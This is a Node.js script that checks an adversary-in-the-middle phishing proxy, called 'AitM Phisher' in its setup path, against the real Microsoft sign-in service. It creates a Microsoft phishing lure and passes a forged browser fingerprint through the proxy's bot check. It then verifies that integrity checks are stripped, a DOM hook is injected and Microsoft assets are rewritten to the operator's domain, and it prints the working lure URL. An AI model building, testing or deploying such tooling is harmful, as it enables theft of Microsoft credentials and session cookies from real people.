// End-to-end check against real Microsoft on the operator's OWN domain, read
// from the app's saved setup. Companion to the "test against real microsoft"
// guide. Usage: node scripts/check-real-microsoft.cjs [baseDomain] [port]
const https = require('https');
const fs = require('fs');
const path = require('path');
const { Engine } = require('../src/main/engine.js');

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
const CA = fs.readFileSync(path.join(__dirname, '..', 'certs', 'ca.pem'));

// Default the domain/port from the packaged app's saved wizard setup.
function savedSetup() {
  try {
    return JSON.parse(fs.readFileSync(
      path.join(process.env.APPDATA, 'AitM Phisher', 'data', 'setup.json'), 'utf8'));
  } catch (err) { return {}; }
}
const setup = savedSetup();
const BASE = process.argv[2] || setup.baseDomain || 'aitm.test';
const HTTPS_PORT = Number(process.argv[3] || setup.httpsPort || 8443);

(async () => {
  const e = new Engine({
    root: path.resolve(__dirname, '..'),
    dataDir: path.join(__dirname, 'diag-data'),
    certDir: path.join(__dirname, '..', 'certs'),
    phishletDir: path.join(__dirname, '..', 'phishlets'),
    baseDomain: BASE,
    httpsPort: 19943,
    httpPort: 19980,
    openExternal: async () => {}
  });
  await e.start();

  const lure = e.createLure({ phishlet: 'microsoft', path: '/' });
  const token = new URL(lure.url).searchParams.get('l');
  console.log(`checking REAL Microsoft on https://login.${BASE}:${HTTPS_PORT}/?l=${token}`);

  const jar = new Map();
  const ck = () => [...jar.entries()].map(([k, v]) => `${k}=${v}`).join('; ');
  const req = (host, p, method, extra, body) => new Promise((resolve) => {
    const r = https.request({
      host: '127.0.0.1', port: 19943, servername: host, method, path: p,
      headers: { host: `${host}:19943`, 'user-agent': UA, accept: 'text/html,*/*',
                 ...(jar.size ? { cookie: ck() } : {}), ...extra },
      ca: CA, timeout: 40000
    }, (res) => {
      for (const c of [].concat(res.headers['set-cookie'] || [])) {
        const [pr] = c.split(';'); const i = pr.indexOf('=');
        if (i > 0) jar.set(pr.slice(0, i).trim(), pr.slice(i + 1).trim());
      }
      const ch = []; res.on('data', (c) => ch.push(c));
      res.on('end', () => resolve({ status: res.statusCode,
        location: res.headers.location || null, body: Buffer.concat(ch).toString('utf8') }));
    });
    r.on('error', (er) => resolve({ status: 0, error: er.message }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -1, error: 'timeout' }); });
    if (body) r.write(body); r.end();
  });
  const fix = (l) => (!l ? { host: `login.${BASE}`, path: '/' }
    : /^https?:\/\//.test(l) ? (u => ({ host: u.hostname, path: u.pathname + u.search }))(new URL(l))
    : { host: `login.${BASE}`, path: l });

  let target = { host: `login.${BASE}`, path: `/?l=${token}` };
  let microsoftPage = null;
  const hops = [];

  for (let i = 0; i < 14; i++) {
    const { host, path: p } = target;
    const res = await req(host, p, 'GET', { referer: `https://login.${BASE}:${HTTPS_PORT}/` });
    const fp = /Checking your browser/.test(res.body);
    const decoy = /could not find the page/i.test(res.body);
    const real = /loginfmt|Sign in|Redirecting/i.test(res.body) && /ESTS|ests|msftauth|loginfmt/.test(res.body);
    hops.push(`${host}${p} -> ${res.status}${res.location ? ' -> ' + res.location : ''}${decoy ? ' [DECOY]' : ''}${real ? ' [MICROSOFT]' : ''}${fp ? ' [fp page]' : ''}`);

    if (real) { microsoftPage = { body: res.body }; break; }
    if (fp) {
      const n = /nonce:\s*"([^"]+)"/.exec(res.body);
      if (n) {
        const r2 = await req(host, '/.aitm/fp', 'POST', { 'content-type': 'application/json' }, JSON.stringify({
          nonce: n[1], returnTo: p, canvas: 'abcdefghijklmnopqrst', webglVendor: 'Google Inc. (NVIDIA)',
          webglRenderer: 'ANGLE (NVIDIA)', pluginCount: 5, timezoneOffset: 300, webdriver: false,
          languages: ['en-US'], hardwareConcurrency: 16, deviceMemory: 8, ua: UA
        }));
        hops.push(`${host}/.aitm/fp -> ${r2.status} [accepted]`);
        if (r2.status === 204) continue;
      }
    }
    if (!res.location) break;
    target = fix(res.location);
  }
  console.log(hops.join('\n'));

  if (!microsoftPage) { console.log('\nFAIL: never reached a Microsoft page'); await e.stop(); process.exit(1); }
  const b = microsoftPage.body;
  const checks = {
    'loginfmt field': /loginfmt/.test(b),
    'Microsoft auth machinery': /ESTS|ests|msftauth|login\.microsoftonline/i.test(b),
    'no SRI left': !/integrity=/.test(b),
    'DOM hook injected': /data-aitm="1"/.test(b),
    'assets on our domain': !/https:\/\/(?:aadcdn|logincdn)\.(?:msftauth|msauth)\.net/.test(b)
  };
  console.log(`\npage ${(b.length / 1024).toFixed(0)} KB:`);
  for (const [k, v] of Object.entries(checks)) console.log(`  ${v ? 'PASS' : 'FAIL'}  ${k}`);
  const bad = Object.values(checks).filter((x) => !x).length;
  console.log(bad === 0 ? `\nREAL MICROSOFT on ${BASE}: WORKING` : `\n${bad} check(s) failed`);
  console.log(`\nYOUR NEXT STEP (real browser):\n  https://login.${BASE}:${HTTPS_PORT}/?l=${token}`);
  await e.stop();
  process.exit(bad === 0 ? 0 : 1);
})().catch(er => { console.error('ERR', er); process.exit(1); });
